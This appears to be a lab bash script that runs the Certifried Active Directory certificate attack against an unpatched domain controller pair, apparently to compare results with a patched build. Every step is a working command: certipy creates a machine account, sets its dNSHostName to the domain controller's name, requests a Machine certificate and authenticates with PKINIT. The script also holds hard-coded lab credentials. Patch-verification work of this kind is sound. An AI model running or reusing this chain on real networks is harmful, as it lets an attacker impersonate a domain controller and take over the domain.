#!/bin/bash
# 35-587.sh - Certifried preconditions on the unpatched 587 pair, same account
# update path for the later 707 comparison. Runs on Kali in /tmp/pfin.
set -u
export PATH=$HOME/.local/bin:$HOME/cep/bin:$PATH; unset KRB5CCNAME
D=10.0.0.10
A=(-u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip $D -ns $D)
say() { printf '\n[%s] ==== %s ====\n' "$(date +%H:%M:%S)" "$*"; }

say "0 MAQ readback"
bloodyAD --host $D -d lab.local -u alice -p 'P@ssw0rd-alice' get object 'DC=lab,DC=local' --attr ms-DS-MachineAccountQuota 2>&1 | tee maq.txt

say "1 create machine account (no dns flag, update comes next)"
certipy account create "${A[@]}" -user 'PWNED35$' -pass 'MachinePass123!' 2>&1 | tee create.txt

say "2 same update path as the 707 run: set dNSHostName to dc01.lab.local"
certipy account update "${A[@]}" -user 'PWNED35$' -dns dc01.lab.local 2>&1 | tee update.txt

say "3 independent SPN readback"
certipy account read "${A[@]}" -user 'PWNED35$' 2>&1 | tee readback.txt

say "4 Machine template request as the new account"
certipy req -u 'PWNED35$@lab.local' -p 'MachinePass123!' -dc-ip $D -ns $D \
  -target 10.0.0.11 -ca LAB-CA01-CA -template Machine -out pwned35 2>&1 | tee req.txt

say "5 PKINIT as the machine account"
certipy auth -pfx pwned35.pfx -dc-ip $D -ns $D 2>&1 | tee auth.txt

say "6 machine account delete"
certipy account delete "${A[@]}" -user 'PWNED35$' 2>&1 | tee delete.txt

echo "RESULT: ROW35_587_DONE"
